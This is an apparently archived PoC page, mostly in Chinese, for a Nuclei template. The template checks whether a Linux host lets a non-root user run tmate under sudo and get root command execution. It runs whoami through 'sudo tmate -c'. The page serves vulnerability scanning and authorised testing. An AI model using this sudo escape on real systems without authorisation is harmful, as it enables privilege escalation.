---
title: 'privesc-tmate: tmate - Privilege Escalation'
cve: ''
severity: 高危
type: ''
vendor: ''
product: tmate
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-tmate.yaml
biupoc_url: https://poc.biu.life/ti/goLr3gerM10zUmqkOqlHGBbAt_8va9hWyfVmNFN_jjNs5E-55pnhYc3hCwhk1yG3oE4je6ubxWM7fl4aAOY
references:
- https://mygit.osfipin.com/release/139076779
- https://seclists.org/oss-sec/2021/q4/145
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2021/CVE-2021-44512.yaml
- https://github.com/projectdiscovery/nuclei-templates/tree/main/code/privilege-escalation/linux/binary
- https://terminaltrove.com/tmate/
---

# privesc-tmate: tmate - Privilege Escalation

> 数据来源：[BiuPoC](https://poc.biu.life/ti/goLr3gerM10zUmqkOqlHGBbAt_8va9hWyfVmNFN_jjNs5E-55pnhYc3hCwhk1yG3oE4je6ubxWM7fl4aAOY) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：tmate
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

tmate is a terminal multiplexer that allows multiple users to access and collaborate in the same terminal session.

## PoC

```yaml
id: privesc-tmate

info:
  name: tmate - Privilege Escalation
  author: daffainfo
  severity: high
  description: |
    tmate is a terminal multiplexer that allows multiple users to access and collaborate in the same terminal session.
  reference:
    - https://gtfobins.github.io/gtfobins/tmate/
  metadata:
    verified: true
    max-request: 3
  tags: code,linux,tmate,privesc,local

self-contained: true
code:
  - engine:
      - sh
      - bash
    source: |
      whoami

  - engine:
      - sh
      - bash
    source: |
      tmate -c whoami

  - engine:
      - sh
      - bash
    source: |
      sudo tmate -c whoami

    matchers-condition: and
    matchers:
      - type: word
        part: code_1_response
        words:
          - "root"
        negative: true

      - type: dsl
        dsl:
          - 'contains(code_2_response, "root")'
          - 'contains(code_3_response, "root")'
        condition: or
# digest: 4a0a00473045022100d2175f773b38d2432cbdbb5470a4c23fc2697fcd435181ac970c012ad97c93ce02201fdd73c21f42e652410e8a94d91e3268762093f3caea34029e5c8f5b2bf0ec5a:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_privesc-tmate-tmate-privilege-escalation.yaml`](../../pocs/2025/2025_privesc-tmate-tmate-privilege-escalation.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/code/privilege-escalation/linux/binary/privesc-tmate.yaml
- https://mygit.osfipin.com/release/139076779
- https://seclists.org/oss-sec/2021/q4/145
- https://github.com/projectdiscovery/nuclei-templates/blob/main/http/cves/2021/CVE-2021-44512.yaml
- https://github.com/projectdiscovery/nuclei-templates/tree/main/code/privilege-escalation/linux/binary
- https://terminaltrove.com/tmate/
